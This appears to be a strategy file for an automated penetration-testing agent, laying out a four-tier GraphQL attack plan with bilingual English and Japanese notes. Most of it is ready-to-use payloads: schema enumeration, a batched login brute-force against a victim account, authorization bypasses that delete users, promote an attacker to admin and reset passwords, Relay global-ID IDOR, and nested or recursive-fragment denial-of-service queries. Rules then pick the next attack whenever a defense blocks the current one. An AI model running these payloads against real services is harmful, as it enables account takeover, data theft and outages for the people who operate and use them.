---
type: graphql
max_iterations: 4
---

# GraphQL Refinement Strategy

## Tier 1: Introspection probe

```graphql
# Full introspection
query { __schema { types { name fields { name type { name } } } } }

# Type-by-name (when full introspection blocked)
query { __type(name:"AdminMutation") { fields { name args { name type { name } } } } }
query { __type(name:"User") { fields { name } } }

# Schema via __typename traversal
query { node(id:"1") { __typename ... on User { __typename email } } }

# Field name brute-force via aliases (no introspection needed)
{ a: hiddenField b: __schema { queryType { name } } }
```

**成功条件**: oracle Category A signal-A1 (introspection_in_production) confirmed。
**次 tier トリガー**: introspection_disabled (refutation r1) ヒット → Tier 2 へ移行 (informationフィールドを別経路で取得)。

## Tier 2: Aliasing / Batching abuse

```graphql
# Alias overload (rate-limit bypass + amplification)
{
  a1: user(id:"1") { email }
  a2: user(id:"1") { email }
  ...
  a100: user(id:"1") { email }
}

# Batch login bruteforce (single HTTP request, N attempts)
[
  {"query":"mutation { login(email:\"victim@x\",pw:\"pwd1\") { token } }"},
  {"query":"mutation { login(email:\"victim@x\",pw:\"pwd2\") { token } }"},
  ...
  {"query":"mutation { login(email:\"victim@x\",pw:\"pwd1000\") { token } }"}
]

# Field aliasing for hidden fields
{ user(id:"1") { masked: ssn raw: __raw_ssn priv: privateNotes } }

# Operation type enumeration
query Q { ... }
mutation M { ... }
subscription S { ... }
# Server may enforce auth on Query but not Subscription
```

**成功条件**: oracle Category B/C signal confirmed (batching_amplification or alias_resource_amplification)。
**次 tier トリガー**: alias_limit_enforced (refutation r3) → Tier 3 (権限境界バイパス)。

## Tier 3: Field / Mutation authorization bypass + Global ID IDOR

```graphql
# A. Field-level authz bypass (read protected field via user role)
query {
  user(id:"victim_id") {
    email
    isAdmin               # admin-only
    internalNotes         # admin-only
    salaryUSD             # PII
    apiKey                # secret
  }
}

# B. Global ID IDOR (Relay schema)
# Decode existing ID, increment, re-encode
victim_id_b64 = "VXNlcjp2aWN0aW0xMjM="
attacker_decoded = base64.decode(victim_id_b64)  # "User:victim123"
modified = "User:admin1"
attacker_id_b64 = base64.encode(modified)
{ node(id:"<attacker_id_b64>") { ... on User { ... } } }

# C. Mutation authz bypass (write via read-only role)
mutation {
  deleteUser(id:"1") { success }
  promoteUser(id:"attacker_self", role:"admin") { user { role } }
  resetPassword(userId:"victim_id", newPassword:"hacked") { success }
}

# D. Directive abuse to skip authorization
{ secret @skip(if:false) }                  # @skip / @include を強制
{ admin: secret @rest(url:"/api/admin") }    # @rest directive

# E. Fragment-based field smuggling
{
  __schema {
    types {
      ...AdminFragment
    }
  }
}
fragment AdminFragment on AdminUser {
  email
  apiKey
}
```

**成功条件**: Category D/E/G signal confirmed。
**次 tier トリガー**: field_authz_enforced + global_id_authz_enforced + mutation_authz_enforced 全部ヒット → Tier 4。

## Tier 4: Persisted query / Deep nested DoS / WebSocket subscription

```
# A. Persisted query enumeration (ad-hoc query 拒否時)
GET /graphql?id=1
GET /graphql?id=2
...
GET /graphql?id=100   # 既知 query を ID で叩き出す

# Hash-based persisted query
GET /graphql?extensions={"persistedQuery":{"version":1,"sha256Hash":"<hash>"}}
hash の collision ・ leaked hash の DB ダンプを試行

# B. Deep nested query DoS
query {
  user(id:1) {
    friends {                   # depth 1
      friends {                 # depth 2
        friends {               # depth 3
          friends {             # depth 4
            friends {           # depth 5
              friends { name }  # depth 6
            }
          }
        }
      }
    }
  }
}

# Recursive fragment DoS (heavier, no depth limit catches recursion)
fragment F on User { friends { ...F } }
query { user(id:1) { ...F } }

# C. WebSocket subscription bypass
ws://target/graphql
{
  "type":"start",
  "payload":{
    "query":"subscription { allUsers { email phone ssn } }"
  }
}
# subscriptions endpoint may not enforce same auth as HTTP

# D. Field suggestion leak (when typo)
query { user(id:1) { emai } }     # typo
→ "Did you mean 'email'?"          # schema field name leaks
→ 全 field を typo で総当たり
```

**成功条件**: Category F (nested_query_amplification) or H (stack_trace_exposed) confirmed OR WebSocket で field bypass。
**尽きたら**: `refuted_with_all_tiers` → defense analysis。

## Tier Priority Rules

- 前回 oracle が **introspection_disabled (r1)** → Tier 2 (alias / batching でも情報取得試行) または Tier 4 D (suggestion leak で field 列挙)
- **depth_limit_enforced (r2)** → Tier 3 (depth でなく breadth: alias overload)
- **alias_limit_enforced (r3)** → Tier 4 (persisted query 経由)
- **field_authz_enforced (r4)** → Tier 3 D/E (directive / fragment 経由)
- **global_id_authz_enforced (r5)** → Tier 3 A/C (mutation / field-level)
- **mutation_authz_enforced (r6)** → Tier 4 C (subscription endpoint)
- **error_messages_sanitized (r7)** → Tier 4 D (field suggestion で代替)
- **introspection_partial (i1)** → Tier 1 (`__type(name:...)` で個別 type を試行)
- **alias_threshold_unknown (i2)** → Tier 2 で段階的に増やす
- **field_null_but_no_error (i3)** → Tier 3 (fragment / aliased query で別経路)
- **persisted_query_only (i4)** → Tier 4 A (persisted query DB enum)

## tooling 推奨

- graphql-voyager: 取得した schema の可視化
- InQL Burp extension: introspection 自動化 + suggestion leak
- clairvoyance: introspection 無効環境での schema 推論
- batchql: batching / alias attack ペイロード生成
- graphql-cop: GraphQL 固有の自動 audit
